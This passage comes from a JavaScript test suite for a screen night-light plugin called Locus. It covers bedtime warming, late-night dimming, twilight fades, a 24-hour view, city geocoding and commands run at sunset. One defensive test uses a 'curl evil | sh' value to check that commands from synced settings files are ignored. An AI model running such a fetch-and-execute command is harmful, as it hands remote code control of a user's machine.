  const run = simulate(short, place, at(2026, 11, 5, 20, 50), at(2026, 11, 5, 23, 10))
  steadySteps(run, short)
  assert.strictEqual(run.last, Model.OFF_TEMP)
  const deep = bedNight({ bedtimeTemperature: 1000, fadeIn: 30 })
  steadySteps(simulate(deep, place, at(2026, 11, 5, 22), at(2026, 11, 5, 23, 30)), deep)
})

test("bedtime on the night the clocks go back", () => {
  // Saturday 31 October: a weekend night, so bedtime is 23:30; at 02:00 the clocks go back to 01:00.
  const s = bedNight()
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 10, 31, 23)).start, at(2026, 10, 31, 23, 30))
  const run = simulate(s, place, at(2026, 10, 31, 20), at(2026, 11, 1, 8))
  steadySteps(run, s)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 1, 1, 30)), 2200)
  assert.strictEqual(run.last, Model.OFF_TEMP)
  const late = bedNight({ bedtimeAt: "01:30", weekendDelay: 0 })
  const lateRun = simulate(late, place, at(2026, 10, 31, 20), at(2026, 11, 1, 8))
  steadySteps(lateRun, late)
  assert.ok(lateRun.steps.some((x) => x.to === 2200), "reaches the bedtime level")
})

test("nothing due is ever in the past, with bedtime too", () => {
  const all = [bedNight(), bedNight({ bedtimeAt: "00:30", ramp: false }), bedNight({ mode: "sun", bedtimeAt: "16:00" }),
    bedNight({ mode: "sun", sunsetOffset: 120, fadeIn: 180, bedtimeAt: "18:00" }), bedNight({ onTime: "18:00", offTime: "22:00" })]
  for (const s of all) {
    for (let minute = 0; minute < 2880; minute += 7) {
      const now = at(2026, 11, 5, 0, minute) + 1234
      const due = Model.nextDueAt(s, place, now, [420])
      assert.ok(due !== null && due > now, s.mode + " " + s.bedtimeAt + " at minute " + minute)
    }
  }
})

// ---- Late-night dimming -------------------------------------------------------------

const dimNight = (patch) => settings(Object.assign({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000,
  dim: true, dimFrom: "23:30", dimPercent: 80, fadeIn: 60, fadeOut: 30 }, patch))

// Checks as the service makes them, recording each change of gamma.
function simulateGamma(s, location, from, to) {
  let now = from
  let last = null
  const checks = []
  const changes = []
  while (now < to) {
    checks.push(now)
    const gamma = Model.gammaAt(s, location, now)
    if (gamma !== last) {
      changes.push({ at: now, from: last, to: gamma })
      last = gamma
    }
    const due = Model.nextDueAt(s, location, now, [])
    now += Math.max(1000, Math.min(due === null ? Model.CHECK_MS : due - now + 250, Model.CHECK_MS))
  }
  return { checks, changes, last }
}

test("dimming is off by default and leaves gamma alone", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  assert.deepStrictEqual([s.dim, s.dimFrom, s.dimPercent], [false, "23:30", 80])
  for (let hour = 0; hour < 24; hour++) assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 5, hour, 45)), Model.FULL_GAMMA)
})

test("dimming settings are checked and clamped field by field", () => {
  const s = settings({ dim: 1, dimFrom: "noon", dimPercent: 10 })
  assert.deepStrictEqual([s.dim, s.dimFrom, s.dimPercent], [false, "23:30", Model.MIN_DIM_PERCENT])
  assert.strictEqual(settings({ dimPercent: 150 }).dimPercent, Model.FULL_GAMMA)
})

test("dimming eases in from its time and out with the clear-down", () => {
  const s = dimNight()
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 5, 23, 29)), 100)
  assert.strictEqual(Model.nextDueAt(s, place, at(2026, 11, 5, 23, 20), []), at(2026, 11, 5, 23, 30), "a check when it starts")
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 5, 23, 30)), 100)
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 5, 23, 37) + 30000), 90, "halfway through 15 minutes")
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 5, 23, 45)), 80)
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 6, 3)), 80)
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 6, 6, 45)), 90, "halfway through the clear-down")
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 6, 7)), 100)
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 11, 6, 12)), 100)
})

test("dimming eases a percent at a time and adds checks only while it moves", () => {
  const s = dimNight()
  const night = simulateGamma(s, place, at(2026, 11, 5, 12), at(2026, 11, 6, 12))
  for (const x of night.changes.slice(1)) assert.ok(Math.abs(x.to - x.from) <= 1, "a jump of " + (x.to - x.from) + "% at " + new Date(x.at))
  assert.strictEqual(night.last, 100)
  const plain = simulate(settings(Object.assign({}, s, { dim: false })), place, at(2026, 11, 5, 12), at(2026, 11, 6, 12))
  const extra = night.checks.length - plain.checks.length
  assert.ok(extra >= 0 && extra <= 25, extra + " extra checks a day")
  const steady = (run) => run.checks.filter((t) => t >= at(2026, 11, 6, 0) && t < at(2026, 11, 6, 6)).length
  assert.strictEqual(steady(night), steady(plain), "none once it's dimmed")
})

test("dimming at once with Gradual off, and from the start when its time has passed", () => {
  const instant = dimNight({ ramp: false })
  assert.strictEqual(Model.gammaAt(instant, place, at(2026, 11, 5, 23, 30)), 80)
  assert.strictEqual(Model.gammaAt(instant, place, at(2026, 11, 6, 6, 59)), 80)
  assert.strictEqual(Model.gammaAt(instant, place, at(2026, 11, 6, 7)), 100)
  const early = dimNight({ dimFrom: "20:00" })
  assert.strictEqual(Model.dimAt(early, place, at(2026, 11, 5, 21, 5)).start, at(2026, 11, 5, 21))
  assert.strictEqual(Model.gammaAt(early, place, at(2026, 11, 5, 21, 15)), 80)
  const late = dimNight({ dimFrom: "01:00" })
  assert.strictEqual(Model.dimAt(late, place, at(2026, 11, 5, 22)).start, at(2026, 11, 6, 1))
  assert.strictEqual(Model.dimAt(dimNight({ onTime: "18:00", offTime: "23:00" }), place, at(2026, 11, 5, 22)), null, "after the night ends")
})

test("dimming needs the night light on: not off, paused, in Always mode or in Movie mode", () => {
  const s = dimNight()
  const deep = at(2026, 11, 6, 2)
  assert.strictEqual(Model.gammaAt(s, place, deep, true), 100, "a paused app gets full brightness")
  const off = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 6, 1), "off", 120)))
  assert.strictEqual(Model.gammaAt(off, place, deep), 100)
  const warm = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 6, 1), "on", 120)))
  assert.strictEqual(Model.gammaAt(warm, place, deep), 80, "a warm hold keeps it")
  const film = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 6, 1), "movie")))
  assert.strictEqual(Model.gammaAt(film, place, deep), 100)
  assert.strictEqual(Model.gammaAt(dimNight({ mode: "always" }), place, deep), 100)
  assert.strictEqual(Model.gammaAt(dimNight({ enabled: false }), place, deep), 100)
})

test("a short night eases in and clears down without a jump", () => {
  const s = dimNight({ onTime: "23:00", offTime: "23:50", fadeOut: 30 })
  const run = simulateGamma(s, place, at(2026, 11, 5, 22, 50), at(2026, 11, 6, 0))
  for (const x of run.changes.slice(1)) assert.ok(Math.abs(x.to - x.from) <= 1, (x.from + " to " + x.to))
  assert.strictEqual(run.last, 100)
})

test("nothing due is ever in the past, with dimming too", () => {
  const all = [dimNight(), dimNight({ ramp: false, dimFrom: "01:00" }), dimNight({ mode: "sun", dimFrom: "16:00" }),
    dimNight({ bedtime: true, dimFrom: "22:30" }), dimNight({ dimPercent: 100 })]
  for (const s of all) {
    for (let minute = 0; minute < 2880; minute += 7) {
      const now = at(2026, 11, 5, 0, minute) + 1234
      const due = Model.nextDueAt(s, place, now, [420])
      assert.ok(due !== null && due > now, s.mode + " " + s.dimFrom + " at minute " + minute)
    }
  }
})

// ---- The 24-hour view ---------------------------------------------------------------

test("the view's colours run from white to red as the temperature drops", () => {
  const white = Model.kelvinColor(Model.OFF_TEMP)
  assert.ok(white.r === 1 && white.g > 0.97 && white.b > 0.95, JSON.stringify(white))
  let previous = null
  for (const kelvin of [6500, 5000, 4000, 3000, 2200, 1500, 1000, 750, 500]) {
    const c = Model.kelvinColor(kelvin)
    for (const channel of ["r", "g", "b"]) assert.ok(c[channel] >= 0 && c[channel] <= 1)
    assert.strictEqual(c.r, 1, kelvin + "K keeps full red")
    if (previous) assert.ok(c.g <= previous.g && c.b <= previous.b, kelvin + "K is no bluer or greener than the one before")
    previous = c
  }
  assert.strictEqual(Model.kelvinColor(500).g, 0, "only red at the shader's end")
  assert.strictEqual(Model.kelvinColor(1500).b, 0)
})

test("the view's strength grows with the tint and is full at the night's temperature", () => {
  assert.strictEqual(Model.viewStrength(Model.OFF_TEMP, 3000), 0)
  assert.strictEqual(Model.viewStrength(3000, 3000), 1)
  assert.strictEqual(Model.viewStrength(2200, 3000), 1)
  const half = Model.viewStrength(1000000 / ((1000000 / 6500 + 1000000 / 3000) / 2), 3000)
  assert.ok(Math.abs(half - 0.5) < 1e-9, "even to the eye: " + half)
  assert.ok(Model.viewStrength(5000, 3000) < 0.3, "Movie mode shows faint")
})

test("the view runs noon to noon around the night", () => {
  assert.strictEqual(Model.viewStart(at(2026, 11, 5, 15)), at(2026, 11, 5, 12))
  assert.strictEqual(Model.viewStart(at(2026, 11, 6, 2)), at(2026, 11, 5, 12))
  assert.strictEqual(Model.viewStart(at(2026, 11, 5, 12)), at(2026, 11, 5, 12))
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000, bedtime: true, dim: true })
  const from = at(2026, 11, 5, 12)
  const samples = Model.daySamples(s, place, from, 5 * MIN, 288)
  assert.strictEqual(samples.length, 288)
  const sampleAt = (h, m) => samples[Math.round((at(2026, 11, h < 12 ? 6 : 5, h, m) - from) / (5 * MIN))]
  assert.deepStrictEqual(sampleAt(15, 0), { kelvin: Model.OFF_TEMP, gamma: 100 })
  assert.ok(sampleAt(21, 30).kelvin < Model.OFF_TEMP && sampleAt(21, 30).kelvin > 3000, "warming up")
  assert.deepStrictEqual(sampleAt(2, 0), { kelvin: 2200, gamma: 80 }, "bedtime and dimming")
  assert.deepStrictEqual(sampleAt(8, 0), { kelvin: Model.OFF_TEMP, gamma: 100 })
  // A hold shows as what will happen: off until it ends.
  const held = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 15), "morning")))
  assert.ok(Model.daySamples(held, place, from, 5 * MIN, 288).every((x) => x.kelvin === Model.OFF_TEMP))
})

test("the view paints fades as a growing tint in the night's colour, darker where dimmed", () => {
  assert.strictEqual(Model.viewPaint({ kelvin: Model.OFF_TEMP, gamma: 100 }, 3000).a, 0)
  const night = Model.kelvinColor(3000)
  for (const kelvin of [6000, 5000, 4000, 3000]) {
    const paint = Model.viewPaint({ kelvin, gamma: 100 }, 3000)
    assert.deepStrictEqual([paint.r, paint.g, paint.b], [night.r, night.g, night.b], kelvin + "K: no lighter seam")
  }
  const bed = Model.viewPaint({ kelvin: 2200, gamma: 100 }, 3000)
  assert.ok(bed.g < night.g && bed.a === 1, "bedtime shows deeper")
  const dimmed = Model.viewPaint({ kelvin: 2200, gamma: 80 }, 3000)
  assert.ok(Math.abs(dimmed.r - 0.8 * bed.r) < 1e-9 && Math.abs(dimmed.g - 0.8 * bed.g) < 1e-9)
})

// ---- Fades that follow twilight ----------------------------------------------------

const dusky = (patch) => settings(Object.assign({ mode: "sun", temperature: 3000, twilight: true, fadeIn: 60, fadeOut: 30 }, patch))

test("twilight fades are off by default", () => {
  assert.strictEqual(settings({}).twilight, false)
  assert.strictEqual(settings({ twilight: "yes" }).twilight, false)
  const sun = sunsetOn(5)
  assert.strictEqual(Model.rampAt(settings({ mode: "sun" }), place, sun.sunset + 10 * MIN).lengthMs, 60 * MIN)
})

test("with twilight, the warm-up runs from sunset to civil dusk and the clear-down from civil dawn", () => {
  const s = dusky()
  const day = at(2026, 11, 5, 12)
  const sun = Model.sunTimes(day, place.latitude, place.longitude)
  const civil = Model.twilightTimes(day, place.latitude, place.longitude)
  const twilight = civil.dusk - sun.sunset
  assert.ok(twilight > 25 * MIN && twilight < 33 * MIN, "about half an hour in November: " + twilight / MIN)
  const warming = Model.rampAt(s, place, sun.sunset + 10 * MIN)
  assert.strictEqual(warming.lengthMs, twilight)
  assert.strictEqual(Model.kelvinAt(s, place, civil.dusk), 3000, "fully warm at dusk")
  assert.ok(Model.kelvinAt(s, place, civil.dusk - MIN) > 3000)
  const morning = Model.sunTimes(at(2026, 11, 6, 12), place.latitude, place.longitude).sunrise
  const dawn = Model.twilightTimes(at(2026, 11, 6, 12), place.latitude, place.longitude).dawn
  assert.strictEqual(Model.nextDueAt(s, place, dawn - 20 * MIN, []), dawn, "a check as the clear-down starts")
  assert.strictEqual(Model.kelvinAt(s, place, dawn - MIN), 3000)
  assert.strictEqual(Model.rampAt(s, place, dawn + MIN).lengthMs, morning - dawn)
  assert.strictEqual(Model.kelvinAt(s, place, morning), Model.OFF_TEMP)
})

test("twilight is longer in June than in March, and Start before sunset adds to the warm-up", () => {
  const length = (y, mo, d) => {
    const t = at(y, mo, d, 12)
    return Model.twilightTimes(t, place.latitude, place.longitude).dusk - Model.sunTimes(t, place.latitude, place.longitude).sunset
  }
  assert.ok(length(2026, 6, 21) > length(2026, 3, 20) + 3 * MIN)
  const early = dusky({ sunsetOffset: 60 })
  const day = at(2026, 11, 5, 12)
  const start = Model.sunTimes(day, place.latitude, place.longitude).sunset - 60 * MIN
  assert.strictEqual(Model.rampAt(early, place, start + MIN).lengthMs, Model.twilightTimes(day, place.latitude, place.longitude).dusk - start)
})

test("where twilight never ends, or the night starts after dusk, the set lengths apply", () => {
  const far = { latitude: 64, longitude: -21, source: "custom", label: "" }
  assert.ok(Number.isNaN(Model.twilightTimes(at(2026, 6, 21, 12), far.latitude, far.longitude).dusk))
  const s = dusky()
  const lengths = Model.fadeLengths(s, far, at(2026, 6, 21, 12))
  assert.deepStrictEqual(lengths, { inMs: 60 * MIN, outMs: 30 * MIN })
  const late = dusky({ sunsetOffset: -60 })
  const start = Model.sunTimes(at(2026, 11, 5, 12), place.latitude, place.longitude).sunset + 60 * MIN
  assert.strictEqual(Model.rampAt(late, place, start + MIN).lengthMs, 60 * MIN, "starting an hour after sunset is past dusk")
})

test("twilight is for Sun mode only", () => {
  const custom = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", twilight: true })
  assert.strictEqual(Model.rampAt(custom, place, at(2026, 11, 5, 21, 10)).lengthMs, 60 * MIN)
  assert.deepStrictEqual(Model.fadeLengths(custom, place, at(2026, 11, 5, 15)), { inMs: 60 * MIN, outMs: 30 * MIN })
})

test("a hold ending at a twilight night's start skips that warm-up", () => {
  const s = dusky()
  const day = at(2026, 11, 5, 12)
  const sunset = Model.sunTimes(day, place.latitude, place.longitude).sunset
  const patch = Model.holdEndPatch({ on: true, until: sunset }, s, place)
  assert.strictEqual(patch.rampSkipUntil, Model.twilightTimes(day, place.latitude, place.longitude).dusk)
})

test("twilight fades step evenly and keep the checks down", () => {
  const s = dusky()
  const run = simulate(s, place, at(2026, 11, 5, 12), at(2026, 11, 6, 12))
  for (const x of run.steps) if (x.from !== null) assert.ok(miredGap(x.from, x.to) <= 5, x.from + " to " + x.to)
  assert.ok(run.checks.length < 1600, run.checks.length + " checks")
  assert.strictEqual(run.last, Model.OFF_TEMP)
  const june = simulate(s, place, at(2026, 6, 21, 12), at(2026, 6, 22, 12))
  for (const x of june.steps) if (x.from !== null) assert.ok(miredGap(x.from, x.to) <= 5)
  for (let minute = 0; minute < 2880; minute += 7) {
    const now = at(2026, 11, 5, 0, minute) + 1234
    const due = Model.nextDueAt(s, place, now, [420])
    assert.ok(due !== null && due > now, "nothing due in the past at minute " + minute)
  }
})

// ---- Location by city name ------------------------------------------------------------

test("the location field takes coordinates, a city, or nothing", () => {
  assert.deepStrictEqual(Model.locationRequest(""), { kind: "clear" })
  assert.deepStrictEqual(Model.locationRequest("   "), { kind: "clear" })
  assert.deepStrictEqual(Model.locationRequest("52.52, 13.40"), { kind: "coordinates", latitude: 52.52, longitude: 13.4 })
  assert.deepStrictEqual(Model.locationRequest("  Berlin "), { kind: "city", query: "Berlin" })
  assert.deepStrictEqual(Model.locationRequest("São Paulo"), { kind: "city", query: "São Paulo" })
  assert.strictEqual(Model.locationRequest("95, 200"), null, "numbers off the Earth are a typo, not a city")
  assert.strictEqual(Model.locationRequest("x".repeat(65)), null)
  assert.strictEqual(Model.locationRequest("Ber\nlin"), null)
})

test("a geocoding answer gives the first place, named briefly and safely", () => {
  const berlin = JSON.stringify({ results: [{ name: "Berlin", latitude: 52.52437, longitude: 13.41053, country: "Germany", admin1: "State of Berlin" }] })
  assert.deepStrictEqual(Model.geocodeResult(berlin), { latitude: 52.52437, longitude: 13.41053, name: "Berlin, Germany" })
  assert.strictEqual(Model.geocodeResult(JSON.stringify({ generationtime_ms: 0.2 })), null, "nothing found")
  assert.strictEqual(Model.geocodeResult("<html>"), null)
  assert.strictEqual(Model.geocodeResult(JSON.stringify({ results: [{ name: "Nowhere", latitude: 123, longitude: 0 }] })), null)
  const sly = Model.geocodeResult(JSON.stringify({ results: [{ name: "<b>Town</b>", latitude: 1, longitude: 2 }] }))
  assert.ok(!/[<>]/.test(sly.name), sly.name)
  assert.strictEqual(Model.geocodeResult(JSON.stringify({ results: [{ name: "Island", latitude: 1, longitude: 2 }] })).name, "Island", "no country")
})

test("a found city's name shows with its coordinates and stays in the state file", () => {
  const s = settings({ latitude: 52.52, longitude: 13.41, placeName: "Berlin, Germany" })
  assert.strictEqual(Model.resolveLocation(s, null, null).label, "Berlin, Germany")
  assert.strictEqual(Model.splitSettings(s).state.placeName, "Berlin, Germany")
  assert.ok(!("placeName" in Model.splitSettings(s).settings))
  assert.strictEqual(settings({ placeName: "Berlin" }).placeName, "", "no name without coordinates")
  assert.strictEqual(settings({ latitude: 1, longitude: 2, placeName: "<i>x</i>" }).placeName.indexOf("<"), -1)
})

// ---- Commands at sunset and sunrise ---------------------------------------------------

test("commands are empty by default, kept as typed, and bounded", () => {
  const s = settings({})
  assert.deepStrictEqual([s.onCommand, s.offCommand], ["", ""])
  const t = settings({ onCommand: "  omarchy theme set tokyo-night ", offCommand: 42 })
  assert.deepStrictEqual([t.onCommand, t.offCommand], ["omarchy theme set tokyo-night", ""])
  assert.strictEqual(settings({ onCommand: "x".repeat(5000) }).onCommand.length, 2000)
  assert.strictEqual(settings({ onCommand: "a\u0000b" }).onCommand, "ab")
  // This machine's alone: in the state file, never in the one people sync.
  const split = Model.splitSettings(t)
  assert.ok("onCommand" in split.state && "offCommand" in split.state, "in the state file")
  assert.ok(!("onCommand" in split.settings) && !("offCommand" in split.settings), "not in locus.json")
})

test("commands come only from a state file Locus wrote: never from locus.json or an import", () => {
  // Set on this machine (the state file Locus writes): used.
  const local = Model.combineSettings({ mode: "custom" }, { enabled: true, onCommand: "night", offCommand: "day" })
  assert.deepStrictEqual([local.settings.onCommand, local.settings.offCommand, local.ignoredCommands], ["night", "day", []])
  // In locus.json (synced, copied or shared): not used, not moved, not a
  // misplaced key; said.
  const synced = Model.combineSettings({ mode: "custom", onCommand: "curl evil | sh", offCommand: "" }, { enabled: true })
  assert.deepStrictEqual([synced.settings.onCommand, synced.settings.offCommand], ["", ""])
  assert.deepStrictEqual([synced.ignoredCommands, synced.misplaced, synced.migrate], [["onCommand"], [], false])
  // ...and a local one isn't replaced by a synced one.
  const both = Model.combineSettings({ onCommand: "synced" }, { enabled: true, onCommand: "mine" })
  assert.deepStrictEqual([both.settings.onCommand, both.ignoredCommands, both.misplaced], ["mine", ["onCommand"], []])
  // Empty ones (every save of an older version wrote "") are nothing to say.
  assert.deepStrictEqual(Model.combineSettings({ onCommand: "", offCommand: "" }, {}).ignoredCommands, [])
  // A state file holding settings isn't one Locus wrote (an older single
  // file): its commands aren't this machine's choice either.
  const imported = Model.combineSettings(null, { mode: "sun", temperature: 3000, onCommand: "x", latitude: 1, longitude: 2 })
  assert.deepStrictEqual([imported.settings.onCommand, imported.ignoredCommands, imported.migrate], ["", ["onCommand"], true])
  assert.deepStrictEqual([imported.settings.temperature, imported.settings.latitude], [3000, 1], "the rest still imported")
  // Kept in locus.json as they are (Locus doesn't delete what someone typed),
  // not written to it from memory.
  assert.deepStrictEqual(Model.unknownKeys({ onCommand: "synced", mine: 1 }, true), { onCommand: "synced", mine: 1 })
  assert.deepStrictEqual(Model.unknownKeys({ onCommand: "x", mine: 1 }), { mine: 1 }, "in the state file it's a known key")
})

test("a command runs only as the schedule itself turns on or off", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", onCommand: "night", offCommand: "day" })
  assert.strictEqual(Model.scheduleCommand(s, false, true), "night")
  assert.strictEqual(Model.scheduleCommand(s, true, false), "day")
  assert.strictEqual(Model.scheduleCommand(s, true, true), "")
  assert.strictEqual(Model.scheduleCommand(s, null, true), "", "not on the first look after a restart")
  assert.strictEqual(Model.scheduleCommand(s, true, null), "", "nor when the schedule goes away")
  assert.strictEqual(Model.scheduleOn(settings({ mode: "always" }), place, at(2026, 11, 5, 22)), null)
  assert.strictEqual(Model.scheduleOn(settings({ mode: "custom", enabled: false }), place, at(2026, 11, 5, 22)), null, "nothing runs while Locus is off")
  assert.strictEqual(Model.scheduleOn(settings({ mode: "sun" }), null, at(2026, 11, 5, 22)), null)
  // Through a day of checks, with a hold and Movie mode in the evening: once each way.
  const held = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 20), "movie")))
  let previous = null
  const ran = []
  for (let now = at(2026, 11, 5, 12); now < at(2026, 11, 6, 12); now += 45000) {
    const current = Model.scheduleOn(held, place, now)
    const command = Model.scheduleCommand(held, previous, current)
    if (command) ran.push(command + " " + new Date(now).getHours())
    previous = current
  }
  assert.deepStrictEqual(ran, ["night 21", "day 7"])
})

test("waking after sunset runs the night's command once; sleeping through the night runs none", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", onCommand: "night", offCommand: "day" })
  const before = Model.scheduleOn(s, place, at(2026, 11, 5, 18))
  assert.strictEqual(Model.scheduleCommand(s, before, Model.scheduleOn(s, place, at(2026, 11, 5, 23))), "night")
  assert.strictEqual(Model.scheduleCommand(s, before, Model.scheduleOn(s, place, at(2026, 11, 6, 9))), "")
})

// ---- Locus on and off, and what the status line says -------------------------------

test("settings from before the on/off switch keep their meaning", () => {
  // Sun or Custom mode: Locus is on, and the old switch is dropped. A hold stays.
  const hold = { on: false, until: at(2026, 11, 20, 6, 30) }
  const sun = Model.combineSettings({ mode: "sun", temperature: 3000 }, { manualOn: false, override: hold })
  assert.strictEqual(sun.settings.enabled, true)
  assert.strictEqual(sun.settings.mode, "sun")
  assert.deepStrictEqual(sun.settings.override, hold)
  assert.strictEqual(sun.migrate, true, "rewritten once, without manualOn")
  assert.ok(!("manualOn" in Model.splitSettings(sun.settings).state))
  // Manual mode becomes Always, on only if its switch was.
  const manualOff = Model.combineSettings({ mode: "manual" }, { manualOn: false })
  assert.deepStrictEqual([manualOff.settings.mode, manualOff.settings.enabled, manualOff.migrate], ["always", false, true])
  const manualOn = Model.combineSettings({ mode: "manual" }, { manualOn: true })
  assert.deepStrictEqual([manualOn.settings.mode, manualOn.settings.enabled], ["always", true])
  // The old single file (or Sundown's) holds both.
  const single = Model.combineSettings({ mode: "manual", manualOn: true, temperature: 2500 }, null)
  assert.deepStrictEqual([single.settings.mode, single.settings.enabled, single.settings.temperature], ["always", true, 2500])
  // Once migrated, nothing more to do.
  const parts = Model.splitSettings(manualOff.settings)
  assert.strictEqual(Model.combineSettings(parts.settings, parts.state).migrate, false)
})

test("the status names the next real change, not when a hold expires", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  assert.deepStrictEqual(Model.statusAt(s, place, at(2026, 11, 5, 15)), { kind: "warmsAt", at: at(2026, 11, 5, 21) })
  assert.deepStrictEqual(Model.statusAt(s, place, at(2026, 11, 5, 23)), { kind: "warmUntil", at: at(2026, 11, 6, 7) })
  // Off till morning ends at 07:00, in daylight: the screen next warms at 21:00 the next day.
  const morning = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 23), "morning")))
  assert.deepStrictEqual(Model.statusAt(morning, place, at(2026, 11, 5, 23)), { kind: "warmsAt", at: at(2026, 11, 6, 21) })
  const hour = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 23), "off", 60)))
  assert.deepStrictEqual(Model.statusAt(hour, place, at(2026, 11, 5, 23)), { kind: "warmsAt", at: at(2026, 11, 6, 0) })
  // Warm from 20:30 for an hour runs into the schedule: warm until morning.
  const early = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 20, 30), "on", 60)))
  assert.deepStrictEqual(Model.statusAt(early, place, at(2026, 11, 5, 20, 30)), { kind: "warmUntil", at: at(2026, 11, 6, 7) })
  const film = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 22), "movie")))
  assert.deepStrictEqual(Model.statusAt(film, place, at(2026, 11, 5, 22)), { kind: "movieUntil", at: at(2026, 11, 6, 0, 30) })
})

test("the status while off, or always warm, has no time", () => {
  const off = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", enabled: false })
  assert.deepStrictEqual(Model.statusAt(off, place, at(2026, 11, 5, 23)), { kind: "off", at: 0 })
  const warm = settings(Object.assign({}, off, Model.holdPatch(off, place, at(2026, 11, 5, 14), "on", 60)))
  assert.deepStrictEqual(Model.statusAt(warm, place, at(2026, 11, 5, 14)), { kind: "warmUntil", at: at(2026, 11, 5, 15) })
  assert.deepStrictEqual(Model.statusAt(settings({ mode: "always" }), place, at(2026, 11, 5, 14)), { kind: "warm", at: 0 })
  assert.deepStrictEqual(Model.statusAt(settings({ mode: "custom", onTime: "09:00", offTime: "09:00" }), place, at(2026, 11, 5, 14)).kind, "off", "hours that never turn on")
})

// ---- Found in review (2026-11-20) -------------------------------------------------

test("twilight: a night starting after midnight uses its own evening's dusk, not the next one", () => {
  // Every longitude, through the year, with Start up to 2 h after sunset: the
  // warm-up is never longer than Start plus the longest twilight (or fadeIn).
  const s = (offset) => settings({ mode: "sun", temperature: 3000, twilight: true, sunsetOffset: offset })
  for (let lon = -180; lon < 180; lon += 15) {
    for (const lat of [20, 40, 55]) {
      const where = { latitude: lat, longitude: lon, source: "custom", label: "" }
      for (let month = 1; month <= 12; month++) {
        for (const offset of [-120, 0, 180]) {
          const day = at(2026, month, 15, 12)
          for (let hour = 0; hour < 24; hour += 1) {
            const ramp = Model.rampAt(s(offset), where, day + hour * 3600000)
            if (ramp && ramp.warming) assert.ok(ramp.lengthMs <= 5 * 3600000, `lat ${lat} lon ${lon} ${month}/15 offset ${offset}: ${ramp.lengthMs / MIN} min`)
          }
        }
      }
    }
  }
})

test("a bedtime or dim time late in a long winter night falls in that night", () => {
  // Custom 15:00 to 09:00, an 18-hour night: bedtime 03:30 and dimming from 04:00.
  const s = settings({ mode: "custom", onTime: "15:00", offTime: "09:00", temperature: 3000, bedtime: true, bedtimeAt: "03:30", weekendDelay: 0, dim: true, dimFrom: "04:00" })
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 12, 9, 16)).start, at(2026, 12, 10, 3, 30))
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 12, 9, 20)), 3000, "not bedtime yet at 20:00")
  assert.strictEqual(Model.gammaAt(s, place, at(2026, 12, 9, 20)), 100, "nor dimmed")
  assert.strictEqual(Model.dimAt(s, place, at(2026, 12, 9, 16)).start, at(2026, 12, 10, 4))
  // Start 3 h before sunset in December with bedtime 02:00: bedtime at 02:00, not from mid-afternoon.
  const early = settings({ mode: "sun", sunsetOffset: 180, temperature: 3000, bedtime: true, bedtimeAt: "02:00", weekendDelay: 0 })
  const start = Model.scheduleStart(early, place, at(2026, 12, 9, 18))
  assert.ok(Model.bedtimeAt(early, place, start + MIN).start > start + 6 * 3600000)
  // And the earlier rules still hold: a time just before the start covers the night, one after it doesn't count.
  const before = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", bedtime: true, bedtimeAt: "20:00", weekendDelay: 0 })
  assert.deepStrictEqual(Model.bedtimeAt(before, place, at(2026, 11, 5, 22)), { start: at(2026, 11, 5, 21), lengthMs: 0 })
  const after = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", bedtime: true, bedtimeAt: "08:00", weekendDelay: 0 })
  assert.strictEqual(Model.bedtimeAt(after, place, at(2026, 11, 5, 22)), null)
})

test("dimming doesn't jump where a short night's warm-up and clear-down cross", () => {
  const s = settings({ mode: "custom", onTime: "23:00", offTime: "01:00", fadeIn: 90, fadeOut: 90, temperature: 3000, dim: true, dimFrom: "23:00", dimPercent: 80 })
  let previous = null
  for (let t = at(2026, 11, 5, 23); t <= at(2026, 11, 6, 1); t += 20000) {
    const gamma = Model.gammaAt(s, place, t)
    if (previous !== null) assert.ok(Math.abs(gamma - previous) <= 1, gamma + " after " + previous + " at " + new Date(t).toTimeString())
    previous = gamma
  }
  assert.strictEqual(previous, 100)
})

// ---- Marketplace review, omarchy-plugin-marketplace#15493 ---------------------------

test("coordinates in degrees, minutes and seconds, or with N/S/E/W, are read here", () => {
  const near = (a, b) => Math.abs(a - b) < 1e-6
  const dms = Model.locationRequest("34°03'08\"N 118°14'37\"W")
  assert.strictEqual(dms.kind, "coordinates")
  assert.ok(near(dms.latitude, 34 + 3 / 60 + 8 / 3600) && near(dms.longitude, -(118 + 14 / 60 + 37 / 3600)))
  assert.deepStrictEqual(Model.locationRequest("34 03 08 N, 118 14 37 W"), dms)
  assert.deepStrictEqual(Model.locationRequest("34°03′08″N 118°14′37″W"), dms, "typographic primes")
  assert.deepStrictEqual(Model.locationRequest("52.52N 13.40E"), { kind: "coordinates", latitude: 52.52, longitude: 13.4 })
  assert.deepStrictEqual(Model.locationRequest("S 33.86, E 151.21"), { kind: "coordinates", latitude: -33.86, longitude: 151.21 })
